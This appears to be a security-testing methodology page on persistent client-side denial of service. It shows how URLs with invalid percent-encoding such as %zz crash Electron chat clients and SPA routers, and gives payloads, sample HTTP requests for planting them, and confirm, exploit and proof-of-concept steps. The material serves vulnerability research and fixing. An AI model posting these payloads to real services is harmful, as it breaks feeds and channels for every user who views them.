# Invalid Percent-Encoding Client-Side DoS

## Overview

Apps storing and rendering user-supplied URLs vulnerable to persistent client-side DoS when they accept URLs with invalid percent-encoded sequences (`%zz`, `%gg`, `%xx`) but attempt to decode during rendering. Server accepts and persists malformed URL; every client loading that content triggers decode failure → crash or rendering loop.

Two client architectures affected by same root cause:

1. **Electron desktop clients** — URL auth prefix (`user:pass@host`) decoded via `decodeURIComponent()`; throws `URIError` on invalid percent sequences. Uncaught → rendering thread crashes, view permanently inaccessible.
2. **SPAs with client-side routing** — AJAX navigation resolves user-supplied URLs through internal router. Invalid percent sequence throws unhandled error inside routing script, breaking timeline/feed for every user who encounters link.

**Severity:** P3 Medium — persistent DoS affecting all viewers of crafted content.

---

## Indicators of Vulnerability

- App accepts and stores user-supplied URLs (chat messages, posts, tweets, DMs, comments)
- Client-side code calls `decodeURIComponent()`, `new URL()`, or equivalent on stored URL strings
- Navigation or link-preview rendering happens on client (JavaScript), not server
- Cross-platform clients where one (e.g., mobile) strips URL components another (desktop/web) decodes
- SPA/AJAX routing where navigating to URL doesn't trigger full page reload

---

## Variant 1: Electron App URL Parsing Crash

### Exploitation Methodology

Root cause chain:

1. User submits URL with invalid percent sequence in auth prefix from client that silently strips prefix (e.g., mobile).
2. Server accepts and stores raw URL without validating percent-encoded bytes.
3. Desktop/web clients retrieve message, call `decodeURIComponent()` on URL.
4. `decodeURIComponent('%zz')` throws `URIError` — `%zz` is not valid two-hex-digit sequence.
5. Exception propagates uncaught, crashing view.
6. Message persists in history → every subsequent load triggers same crash → permanently inaccessible until admin deletes.

**Cross-platform inconsistency:**

| Client type | Behavior with `http://%zz@host/` |
|---|---|
| Mobile (sender) | Strips auth prefix; URL sends without issue |
| Desktop/web (victim) | Preserves and decodes auth prefix; `decodeURIComponent('%zz')` throws |

### Example Requests and Responses

**Payloads — send as chat message from mobile or API client:**

```
http://%zz@example.com
http://%@example.com        # bare percent with no following chars
http://%gg@example.com      # g is not a hex digit
http://%xx@example.com      # x is not a hex digit
```

**JavaScript crash demonstration:**

```javascript
decodeURIComponent('%zz');  // URIError: URI malformed
decodeURIComponent('%gg');  // URIError: URI malformed
decodeURIComponent('%xx');  // URIError: URI malformed
```

**Server response (accepts without validation):**

```
HTTP/1.1 200 OK
Content-Type: application/json

{"id": "...", "content": "http://%zz@example.com", "status": "sent"}
```

**Observable crash:**
- Desktop client window goes blank or freezes on loading channel
- Browser console shows uncaught `URIError: URI malformed`
- Refreshing reproduces crash every time

---

## Variant 2: SPA Client-Side URL Routing Crash

### Exploitation Methodology

Root cause chain:

1. User sends post/message containing URL with invalid percent sequence (e.g., `https://<app-host>/%xx`).
2. App stores URL, distributes to followers via timeline/feed.
3. Follower loads timeline; SPA fetches and renders feed content via AJAX.
4. Router encounters invalid percent sequence, calls URL parsing function that throws on malformed input.
5. Error unhandled; timeline rendering halts.
6. Affected users see no new content until offending post removed.

**Discovery note:** Often found while fuzzing for XSS using Unicode escape sequences (`%u003e`). Rendering failures from `%u` → pivot to `%gg`/`%zz`/`%xx` to confirm URL parsing crash.

### Example Requests and Responses

**Payloads:**

```
https://<app-host>/%xx
https://<app-host>/%gg
https://<app-host>/path?q=%xx
https://<app-host>/path#%xx
```

**HTTP request:**

```http
POST /api/posts HTTP/1.1
Host: <app-host>
Content-Type: application/json
Authorization: Bearer <token>

{
  "body": "Check this out: https://<app-host>/%xx"
}
```

**Server response (accepts without validation):**

```http
HTTP/1.1 201 Created
Content-Type: application/json

{"id": "123456", "body": "Check this out: https://<app-host>/%xx"}
```

**Observable failure:**
- Timeline/feed stops loading new content
- Console shows uncaught error from routing or URL parsing module
- Affects all followers, not poster
- Resolved only by deleting offending post

---

## Validation and Impact Demonstration

### CONFIRM

```http
POST /api/messages HTTP/1.1
Host: <app-host>
Content-Type: application/json

{"content": "http://%zz@example.com"}
# Expected: 200/201 — server stores URL without rejecting
```

### EXPLOIT

Load channel/feed/thread as second account. Navigate to page rendering stored malformed URL. Expected: client crashes, rendering loop fails, feed stops loading.

### POC — Demonstrate persistence

Reload affected page multiple times. Each reload reproduces crash without additional attacker action. For Electron: close/reopen app, navigate to channel — crash reproduces until admin deletes message. For SPA: hard-refresh feed — feed remains broken until offending post removed.

---

## Key Takeaways

- Invalid percent sequences (`%zz`, `%gg`, `%xx`) = high-value DoS probes for any app rendering user-supplied URLs client-side.
- Persistence amplifies severity: malformed URL stored server-side → one attacker action → indefinite disruption for all viewers.
- SPAs especially exposed: client-side routing = malformed URL in shared link crashes router for every user loading page.
- Cross-platform inconsistency creates gap: mobile strips URL components desktop/web decodes → mobile can inject content that only crashes desktop/web clients.
- Test rendering paths, not input validation paths. Input accepts URL fine; vulnerability lives in rendering code path.
